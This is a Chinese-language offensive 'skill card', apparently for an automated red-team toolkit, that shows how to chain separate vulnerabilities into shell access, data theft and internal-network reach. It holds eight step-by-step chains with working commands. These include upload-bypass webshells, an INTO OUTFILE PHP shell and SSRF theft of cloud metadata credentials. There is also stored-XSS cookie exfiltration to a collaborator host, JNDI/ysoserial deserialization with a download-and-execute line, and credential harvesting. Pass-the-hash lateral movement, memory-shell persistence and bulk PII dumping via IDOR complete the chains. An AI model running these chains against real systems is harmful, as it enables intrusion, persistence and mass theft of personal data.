---
name: chain-orchestration
aliases: ["几个洞连不起来", "越权怎么一路打到shell", "这些洞能串成一条链吗", "低危怎么组合拿权限"]
description: >-
  单个洞都拿到了但连不起来、不知道怎么从越权/注入走到 shell、要一条完整的利用路径交报告、
  多个低危怎么组合时用。触发：库里有 2 个以上 confirmed 却每个单独看都不够拿权限、
  用户问「这些洞串得成一条链吗」「这堆洞直接打到 RCE 行不行」、报告里全是孤立发现缺「一条链」。
  产出：一条带交接物的线性链（每步四栏 + 断点回退 + 末端成果直派下游卡）。
group: route
chain_stage: ⓪ 全域·链编排
absorbed:
  - 单面手法卡的串联口径（本卡只补顺序与交接物，不重写单面手法）
  - 攻击链证据要求（每步命令 + 回显 + 交接物原值）
version: 1.0.0
---

# 组合链编排（把单个洞串成一条能走到 shell / 数据 / 内网的链）

单个洞只能证明「这里有个洞」，报告要的是「从这里能到哪」。本卡只干三件事：定顺序、钉交接物、写断点回退。
一条链成不成立，不取决于单个洞多漂亮，取决于**相邻两步之间有没有一个具体的交接物**。

## 一、触发信号

- 库里有 ≥2 条 `confirmed`，但每条单独看都不够拿权限：越权只读到自己、注入只有报错、上传只落到静态目录。
- 用户原话：「这些洞串得成一条链吗」「这堆洞直接打到 RCE 行不行」「这条线走得通吗」「怎么从这儿到 shell」。
- 报告里全是孤立发现：一条「存在 SQL 注入」、一条「存在 IDOR」，缺「从这里能到哪」这一节。
- 已经能写出第 1 步和第 N 步，中间的交接物还空着——有目标、无路径。
- 同一资产上攒了 3 条以上 low/medium，`redteam_score_list` 还是 0。
- 拿到 shell 却说不清「是怎么进来的」：链没落库，报告复现断在第 1 步。
- 反面信号（不从本卡走）：只有一个洞且它自己就到 shell，直接上单面卡，不必编链。

## 二、判据（链级别，不是单洞级）

| 档 | 判定 | 门槛（缺一条即降档） |
|---|---|---|
| `chain-confirmed` | 链走通，末端有执行 / 数据证据 | ① 每相邻两步都有具名交接物；② 末端证据是命令回显或数据行数；③ 每步留下可复现命令原文 |
| `chain-partial` | 走到第 N 步就断 | 写清断点在第几步、缺的交接物是什么、缺的是权限 / 网络 / 格式哪一类 |
| `chain-hypothesis` | 有交接物但未实测 | 交接物是从响应体、配置、报错里读到的真值（一个 token、一个绝对路径），不是推测出来的形状 |
| `false-chain` | 两个互不相干的洞硬拼 | 中间缺交接物：A 的产物不是 B 的输入，或格式不被 B 接受 |

硬门槛：链上每相邻两步必须有**交接物**——A 步的产物正是 B 步的输入，而且是具体值：一个会话 Cookie / 一个 Bearer token / 一组 STS 三件套 / 一个上传返回的绝对路径 / 一套 DB host+user+pass / 一个 NTLM hash / 一把私钥 / 一个桶名 / 一个内网 CIDR / 一条「加号成功」的回执。写不出交接物的两段发现，就是两段孤立发现，不算链。

## 三、命令（八条经典链，每步四栏：输入物 → 动作 → 判据 → 失败回退）

先建链账本，八条链共用；每步追加一行，后面 3.1–3.8 的每步都往这里写：

```bash
RUN=<RUN>; CH=$RUN/chain.md; mkdir -p "$RUN"
printf '| 步 | 卡 | vuln_id | 交接物 | 命令 | 回显 |\n|---|---|---|---|---|---|\n' >> "$CH"
# 记一步（交接物写原值，token/hash 落文件并在账本里写路径）
printf '| ① | credential-attack | 1024 | cookie=JSESSIONID=<VAL> | %s | %s |\n' "<CMD>" "<ECHO>" >> "$CH"
```

### 3.1 后台弱口令 → 上传点 → 上传器 shell → 一次性执行回显 → 提权 → 隧道

| 输入物 | 动作 | 判据 | 失败回退 |
|---|---|---|---|
| 后台登录 URL `<TARGET>/admin/login` + 一个账号格式 | ① 弱口令 12 组遍历：`curl -s -o /dev/null -w '%{http_code}\n' -d 'username=<USER>&password=<PASS>' <TARGET>/admin/login` | `302` 且带 `Set-Cookie: JSESSIONID=` / `satoken=` | 换 `auth-oracle-enum` 拿账号表再 `credential-attack` 喷洒；回同一句文案时先判闸门 `admin-panel-gate` |
| 后台会话 Cookie | ② 翻功能树找上传点：`curl -b '<COOKIE>' <TARGET>/admin/menu/list`，头像 / 模板 / 导入三处逐一看 | 响应 JSON 里有 `uploadPath` / `import` / `path` 字段 | `admin-console-postauth` 六件事逐项过，先定位上传点 / SQL 执行点 / 命令执行点 |
| 上传接口 + 允许的扩展名 | ③ 解析差异落马：`.jsp;.jpg`、`.jsp%00.jpg`、`.php5`、`.phtml`；`.htaccess` 写 `AddType application/x-httpd-php .jpg` | 返回的 path 直接 GET 回 `200`，且长度与静态图不同 | `upload-getshell` 解析矩阵；全封时改走 3.7 的文件包含 |
| 可访问的马 URL `<SHELL>` | ④ 一次性执行取回显：`curl -s '<SHELL>?pass=<PASS>&cmd=id'`（冰蝎马用客户端） | 回显含 `uid=33(www-data)` / `iis apppool\` | 换参数名与加密器，改哥斯拉；`webshell-toolkit` 一把梭 |
| 应用层 shell | ⑤ 提权面四读：`id; uname -a; sudo -n -l; find / -perm -4000 2>/dev/null` | 命中一条可用向量（NOPASSWD / SUID / `cap_setuid+ep`） | `host-identity-boundary` 判容器还是宿主；容器内先看 `/.dockerenv` 与挂载 |
| root 或已可出网的应用账号 | ⑥ 建隧道：`./suo5 -t <SHELL> -l 127.0.0.1:1080 --auth '<PASS>'` | `curl -x socks5h://127.0.0.1:1080 http://<INNER>/` 回 `200` | `tunnel-c2` 换 chisel / frp / iodine；出网封死时找双网卡跳板 |

**本条链的最短验证路径**：①→③→④——能登后台、马 URL 打得开、回显里有 `uid=`，三点齐即成立。

### 3.2 未认证 Nday → 命令回显 → 凭据收割 → 同口令横向 → 内网

| 输入物 | 动作 | 判据 | 失败回退 |
|---|---|---|---|
| 指纹带回的版本串（`Server` 头 / body 里的 `v3.2.1`） | ① 打 Nday：`redteam_poc_search` 取模板 → `nuclei -t <TPL> -u <TARGET>` | 模板回 `vulnerable` 且命令回显可读 | 本机模板库无果就做补丁对比；或改打认证前接口 |
| RCE 端点 | ② 只读命令：`curl -s '<TARGET>/<PATH>?cmd=id'` | 回显 `uid=` / `whoami` 输出 | 无回显改带外：`curl 'http://<COLLAB>/$(id)'`，看 `<COLLAB>` 命中 |
| 命令执行能力 | ③ 凭据收割四条：`cat .env config.php application.yml`、`history`、`ls -la ~/.ssh`、`ps aux \| grep -i pass` | 拿到一组能登录的凭据（明文或 hash） | `host-credential-harvest` 补路径；内存里的口令走 dump |
| 一组凭据 | ④ 同口令横向一次（不跑字典）：`nxc smb <CIDR> -u <U> -p '<P>'` / `sshpass -p '<P>' ssh <U>@<HOST> id` | 一台以上回 `Pwn3d!` / 回 `uid=` | 明文不通改 PtH：`nxc smb <CIDR> -H <HASH>`，按 `lateral-movement` 走 |
| 第二台主机 | ⑤ 从第二台找内网：`ip route; arp -a; ss -tnp` | 出现新的 `10.` / `172.16.` / `192.168.` 段 | `host-topology-recon`；无新段就回 ① 换资产，不在原地耗 |
| 新网段 + 隧道 | ⑥ 铺面：`nmap -sT -Pn -p- <CIDR> -oA <RUN>/scan` 或 `gogo -i <CIDR>` | 存活清单 ≥1 台且服务指纹可读 | `tunnel-c2` 先修通道；`internal-pivot-scan` 接四段推进 |

**本条链的最短验证路径**：①→②→③——有洞、有回显、有可用凭据，三条齐即成立。

### 3.3 SSRF → 云元数据 STS → 列对象存储 → 桶内源码 → 数据库口令 → 直连 → 全量数据

| 输入物 | 动作 | 判据 | 失败回退 |
|---|---|---|---|
| SSRF 参数（`url=` / `image=` / `webhook=`） | ① 打元数据：`curl -s '<TARGET>/fetch?url=http://169.254.169.254/latest/meta-data/'`（阿里云换 `100.100.100.200`） | 回 `iam/`、`ram/`、`instance-id` 一类目录清单 | `ssrf` 换协议与编码；只盲回时用 `<COLLAB>` 判出网，再用时间差推内网 |
| 元数据根可达 | ② 取临时凭据：`.../latest/meta-data/iam/security-credentials/<ROLE>`（AWS）或 `.../ram/security-credentials/<ROLE>`（阿里） | 回 `AccessKeyId` + `AccessKeySecret` + `SecurityToken` | IMDSv2 拦时先 `PUT .../api/token` 拿 `X-aws-ec2-metadata-token` 再带头发；容器里找 `AWS_*` 环境变量 |
| STS 三件套 | ③ 落本地验身份：写 `~/.aws/credentials` 后 `aws sts get-caller-identity`；阿里用 `aliyun sts GetCallerIdentity` | 回账号 ID + ARN，凭据可用 | 直接拿 AK 打对象存储端点试读；权限被裁就只打单个 bucket |
| 云身份 | ④ 列桶：`aws s3 ls` / `ossutil ls` / `curl https://<BUCKET>.oss-cn-<REGION>.aliyuncs.com/?prefix=` | 桶清单 ≥1 且能 list | `cloud-asset-osint` 按域名猜桶名；list / read / write / delete 四个动作分开测 |
| 桶可读 | ⑤ 拉源码与配置：`aws s3 cp --recursive s3://<BUCKET>/ <RUN>/dump/` | 落盘里有 `application.yml` / `.env` / `config.php` / `*.sql` | 只读单文件时按 key 猜：`backup/`、`www/`、`.git/`、`dist/` |
| 配置文件 | ⑥ 抽 DB 口令：`grep -rEi 'jdbc:\|DB_HOST\|password\|secret' <RUN>/dump` | 拿到 host + user + pass 三件套 | 抽不到就找 CI 变量、`*.bak`、日志里的连接串 |
| DB 凭据 | ⑦ 直连看数据面：`mysql -h <DB> -u <U> -p'<P>' -e 'select user(),@@version'` | 登录成功且能看到业务库表 | DB 在内网不可达就先接 3.1 ⑥ 的隧道；只回错口令时核对库名与来源白名单 |

**本条链的最短验证路径**：①→②→③——SSRF 能打元数据、能取到 STS、STS 能验身份，链就成立。

### 3.4 路径穿越读 `.env`/`application.yml` → DB 口令 → 直连 → `INTO OUTFILE`/UDF → 写马执行

| 输入物 | 动作 | 判据 | 失败回退 |
|---|---|---|---|
| 文件读参数（`file=` / `download=` / `path=`） | ① 读配置：`curl -s '<TARGET>/download?file=../../../../.env'`；再换 `%2e%2e%2f`、`....//`、`..%5c` | `200` 且 body 含 `DB_HOST=` / `spring.datasource` | `path-traversal-read` 编码矩阵；按 `application.yml` → `config.php` → `WEB-INF/classes/*.properties` 顺序试 |
| 配置文件正文 | ② 抽口令：`grep -Ei 'datasource\|redis\|password\|secret' <FILE>` | host + user + pass 齐 | 口令加密时在同一份配置里找密钥；找不到转 3.3 摸对象存储 |
| DB 三件套 | ③ 直连：`mysql -h <DB> -u <U> -p'<P>' -e 'select @@version,user()'` | 回版本号与当前用户 | 3306 不可达 → 隧道转发 / SSRF gopher 打内网 DB |
| DB 会话 | ④ 探写出条件：`select @@secure_file_priv, @@plugin_dir;` `show variables like 'general_log%';` | `secure_file_priv` 为空或指向可写目录 | 全封就走 `general_log` 写文件；SQL Server 对照 `db-privesc` 的 `xp_cmdshell` |
| 可写目录 + Web 根路径 | ⑤ 写马：`select '<?php system($_GET[c]);?>' into outfile '/var/www/html/x.php'` | 语句成功、文件出现在 Web 根 | 换 `into dumpfile`，或上传点写内容；`LOAD_FILE` 同权时反向确认路径 |
| Web 根可访问 | ⑥ 触发执行：`curl -s '<TARGET>/x.php?c=id'` | 回显 `uid=` | `db-privesc` 的 UDF 路线；`arbitrary-write-to-rce` 五链选一 |

**本条链的最短验证路径**：①→②→③——能读到配置、配置里有口令、口令能登进 DB，链就成立。

### 3.5 IDOR 单点读 → 导出接口 → 全量 PII → 字段拼装 → 完整人员档案

| 输入物 | 动作 | 判据 | 失败回退 |
|---|---|---|---|
| 一个对象 id（`/api/user/1001`） | ① 双账号差分：A 票读 A 的 id、B 票读 A 的 id —— `curl -H 'Authorization: Bearer <B>' <TARGET>/api/user/1001` | B 票回 A 的数据（`200` + A 的手机号） | `idor-bola` 换 id 形态（uuid / 自增 / 编码 id）；写接口一起测 |
| 越权读成立 | ② 找批量出口：`/api/user/export`、`/api/user/list?pageSize=1000`、`/api/report/download` | 单次回 ≥100 行结构化数据 | `api-bulk-dump` 的 list 接口清单；导出走异步任务时先抓任务回执 |
| 批量接口 | ③ 翻到底：`for p in $(seq 1 500); do curl -s "<API>&pageNum=$p" >> <RUN>/p.jsonl; done; wc -l <RUN>/p.jsonl` | 落盘行数 = 服务端 `total`（差 ≤1 页） | 换 `offset` / `lastId` 游标；翻到 0 新增即停，并记 `total` 作对照 |
| 半张表 A（id + 打码手机号） | ④ 拼字段：B 给 id + 真名、C 给 id + 卡号，按 id join | join 后主表行数不丢不涨，关键列非空率 ≥95% | `data-join-assembly` 换 join key（工号 / 手机号哈希）；冲突行单列不硬合 |
| 完整档案 | ⑤ 计口径：`pandas` 统计每列非空率与去重行数 | 每行 ≥5 字段（姓名 / 手机 / 证件 / 卡 / 地址）且能指向唯一人 | `data-quality-verify` 复核条数、脱敏对照、覆盖率分母 |

**本条链的最短验证路径**：①→②→③——越权能读他人、有批量出口、行数对得上 `total`，链就成立。

### 3.6 存储型 XSS 打后台 → 后台会话 → 管理员接口 → 加账号 → 后台接管

| 输入物 | 动作 | 判据 | 失败回退 |
|---|---|---|---|
| 一条运营会在后台打开的提交（工单备注 / 收款账户 / KYC 字段） | ① 打点：提交 `<script>new Image().src='http://<COLLAB>/c?'+document.cookie</script>`，等审核队列被打开 | `<COLLAB>` 命中带 `JSESSIONID` / `satoken` 的请求 | 回显被转义就换 `<img src=x onerror=fetch('http://<COLLAB>/c?'+document.cookie)>`；`xss-to-admin` 载荷面清单 |
| 后台域 Cookie | ② 重放：`curl -b '<COOKIE>' <TARGET>/admin/user/list` | `200` + 后台数据 / 已登录页面 | HttpOnly 时改打后台 CSRF（`csrf`），或先劫 CSRF token 再提交 |
| 后台会话可读接口 | ③ 找写接口：`/admin/user/add`、`/admin/role/edit`、`/admin/password/reset` | 回 `{"code":0}` 一类成功回执 | 换 `/admin/org/save`、`/admin/config`（配置里常带 SSO 与 AK/SK） |
| 加号成功回执 | ④ 新号登录：`curl -c <RUN>/c.txt -d 'u=<NEW>&p=<PASS>' <TARGET>/admin/login` | 拿到新会话且能开用户管理页 | 只读角色就改打角色提升，或直接重置管理员口令 |
| 新管理员会话 | ⑤ 后台接管：上传点 / SQL 执行点 / 导出点三选一 | 拿到 ≥1 个可交付能力（马、全量导出、命令执行） | 接 3.1 ③ 或 3.4 ⑤ 继续下落 |

**本条链的最短验证路径**：①→②→③——`<COLLAB>` 收到后台 cookie、cookie 能读后台接口、写接口回成功，链就成立。

### 3.7 上传点 → 解析差异 / 文件包含 → 执行 → 内存马驻留 → 断链后仍能回访

| 输入物 | 动作 | 判据 | 失败回退 |
|---|---|---|---|
| 一个收 `multipart/form-data` 的入口（头像 / 附件 / 导入模板） | ① 先落正常马甲：上传 `.jpg` 内含标记文本，记返回 path | 返回 URL GET 回 `200` 且内容与上传一致（没被重渲染） | `upload-getshell` 判落点；被重编码时改打 SVG、zip 解压、文件名注入 |
| 已知可写的上传通道 | ② 解析差异：`.jsp;.jpg`、`.jsp%00.jpg`、`.php5`、`.phtml`、`.htaccess` 带 `AddType` | GET 该文件执行出 `id` 输出，或回 500 带解析栈 | 全封时改打包含：`?page=/uploads/x.jpg`（`lfi-rfi-deep`），或日志 / session 投毒 |
| 可执行 URL | ③ 执行：`curl -s '<EXEC>?c=id'` | 回显 `uid=` | 换马型（冰蝎 AES / 哥斯拉 / 自研加密）；`webshell-toolkit` |
| 一次执行能力 | ④ 转内存驻留：Java 注册 `Filter`、PHP `auto_prepend_file`、.NET `HttpModule` | 删掉磁盘文件后同一 URL 仍回显 | `memory-shell-implant` 三平台选型；失败就落两处（上传 + cron） |
| 已驻留的入口 | ⑤ 断链复访：删原马 → 等一个重启周期 → 再 `curl` | 仍回显 `uid=`，磁盘上无实体 | 有 WAF 特征就换参数名与 header；同时留 `tunnel-c2` 的通道做备用入口 |
| 稳定回访点 | ⑥ 登记并建隧道：`redteam_webshell_add` 后 `./suo5 -t <EXEC> -l 127.0.0.1:1080` | 冰蝎 / 哥斯拉客户端能连 + `socks5h` 打内网回 `200` | `tunnel-c2` 换通道；马被杀转 `av-edr-evasion` |

**本条链的最短验证路径**：①→②→③——能上传、上传物能被当代码执行、回显有 `uid=`，链就成立。

### 3.8 未认证反序列化 → JNDI 出网 → 出网被封改本地 gadget 链 → 执行 → 提权

| 输入物 | 动作 | 判据 | 失败回退 |
|---|---|---|---|
| 疑似反序列化入口（`Cookie: rememberMe=` / `rO0AB` / T3 / `@type`） | ① 判通道：塞 DNSLog 载荷 `curl -b 'rememberMe=<PAYLOAD>' <TARGET>/` | `<COLLAB>` 收到解析记录（证明反序列化真发生） | `deserialization-java` 的 gadget 探测；没回调就换 header 与 body 位置再试 |
| 出网 DNS 可达 | ② JNDI 出网：`java -jar JNDIExploit.jar -i <VPS>`，再打 `jndi:ldap://<VPS>:1389/Basic/TomcatEcho` | `<VPS>` 上有 LDAP 回连 + 命令回显 | 换 `rmi://` / `ldaps://`；高版本 JDK 禁 LDAP 时直接转 ③ |
| JNDI 被裁（出网封 / 版本禁） | ③ 换本地链：`ysoserial` 的 `CC6` / `CB1`，classpath 探测按报错栈里的 commons-collections 版本选 | payload 反连 `<VPS>:<PORT>`，或回显 `id` | 全封时打 `JRMPClient` 二次跳；再不行先确认目标有没有 `readObject` 白名单 |
| 可执行 payload | ④ 执行并稳一手：先 `id`，再 `curl <VPS>/s -o /tmp/s && chmod +x /tmp/s && /tmp/s` | 两次都回显，说明稳定不是偶发 | 命令带特殊字符时改 base64：`echo <B64> \| base64 -d \| sh` |
| 应用层 shell | ⑤ 提权：`id; sudo -n -l; uname -r` | `uid=0`，或命中一条 LPE 向量 | `linux-lpe` / `windows-lpe` 向量表；容器内转 `k8s-container-escape` |
| root / SYSTEM | ⑥ 驻留 + 隧道：内存马 + `./suo5 -t <EXEC> -l 127.0.0.1:1080` | 客户端能连 + `socks5h` 打内网回 `200` | `memory-shell-implant`、`tunnel-c2` |

**本条链的最短验证路径**：①→③→④——有回调、本地 gadget 打得出去、命令有回显，链就成立（②在出网通时是短路）。

## 四、升级路径（链走通后按末端成果分流，不要留在本卡）

| 末端成果 | 判据 | 交给谁 | 交接时必须带 |
|---|---|---|---|
| shell（`uid=` / `nt authority\`） | 命令回显可重复两次 | `postexp/host-identity-boundary` | shell 通道 + `id` 回显 + 容器还是宿主 |
| 数据（结构化行数 + 字段） | 落盘行数与服务端 `total` 对齐 | `biz/data-join-assembly` | 已落盘 JSONL/CSV + 每表字段 + join key |
| 内网可达（`socks5h` 打内网回 200） | 隧道 active 且 `entry_kind` 不是 self-only | `postexp/tunnel-c2` | 监听地址 + 可达 CIDR + 重建命令 |
| 后台（能开用户管理页 / 能加号） | 新会话实测能交互访问页面 | `authz/admin-console-postauth` | 后台 URL + 账号 + 已确认的六个面 |

## 五、常见假阴性（链级，这七条最容易把真链判死）

1. **把「两个洞在同一资产」当成「能串」**：同 IP 不等于同进程同权限——A 洞在网关、B 洞在另一个容器，交接物递不过去。判法：把 A 的产物真的喂给 B 一次，喂得进才算链。
2. **产物格式不被 B 接受**：A 给 base64 的 token，B 要原始字节；A 给 JWT，B 要 PEM。`base64 -d`、urlencode、hex 三种形态各试一次再判链断。
3. **时间窗错过**：验证码、STS、一次性下载链 5 分钟过期，手工来回粘必然超时——两步写进同一个脚本，间隔压到 30 s 内。
4. **权限层不匹配**：拿到的是应用层 DB 账号（只有 `SELECT`），却按 DBA 去试 `INTO OUTFILE`；或拿着 DB 口令但没有网络可达。先 `select user(),@@version` 定层，再决定下一步。
5. **证据缺一环整链被判 candidate**：中间那步只有截图没有原始请求，报告里整条链退回待验证。每步都留请求原文 + 回显原文。
6. **单向 200 当成交接物**：A 响 `200` 但 body 里那串东西 B 用不了（打印出来是 `null`）。交接物必须被打印一次、看一眼、确认非空。
7. **隧道其实没跨过边界**：`entry_kind=self-only`（只在自己 VPS 上开的 socks）链在这里就断了，后面全是从本机打的，不算突破。

## 六、清理与留痕（每步都要落库，否则回滚与报告复现都断）

- 链账本一行四要素：**步号 | 用了哪张卡 | `vuln_id` | 交接物原值**。缺任何一列，这条链在报告里复现不出来，回滚时也找不到从哪一步退回。
- 落库三件套：`redteam_chain_add`（`stage_code` 按链推进从 `recon`→`internet`→`boundary`→`internal`→`target` 改，`tool` 抄命令原文，`result` 抄回显原文）+ `redteam_vuln_add`（每步 confirmed 的洞）+ `redteam_asset_test`（这台的攻击面推进）。
- 交接物存原值：token / hash / 私钥落 `runs/` 下的文件，账本里写文件路径，不写「拿到一个 token」。
- 断链也要留：`chain-partial` 的断点记录就是下一个人的起点，写明「断在第几步、缺哪类交接物」。
- 清理按链逆序：先删 SQL `outfile` 写出去的马、上传的马、dump 文件、payload jar，再删测试加的账号，最后还原被改的配置项（`general_log`、`secure_file_priv` 一类的开关）。
- 隧道与监听在收尾时一并关闭（`tunnel-c2` §六 的顺序：客户端 → 服务端 → 本地监听与路由）。

## 七、与相邻卡的分工

- **单面手法归各工序卡**：越权怎么打、注入怎么注、上传怎么绕、反序列化用哪个 gadget，全在对应卡里；本卡只写「谁先谁后、交接物叫什么、断在哪一步回退到哪张卡」。
- **`hypothesis-ledger` 管并行假设**（多条线同时试、互不阻塞、证伪留原因）；**本卡管线性链**（一条链上顺序固定、每步等上一步的产物）。两者同时可用：账本记分支，本卡记主线。
- **`evidence-gate` 管每一步的档位**（confirmed / candidate 怎么定）；本卡不重定档，只把「交接物不合格」的两段判成 `false-chain`。
- **`phase-gate` 管阶段推进**；本卡判出 `chain-confirmed` 才允许在进度里写「这条线通了」。
- **`report-deliver` 管出报告**；本卡交的就是「链」这一列，报告里每步必须带命令原文与回显原文。
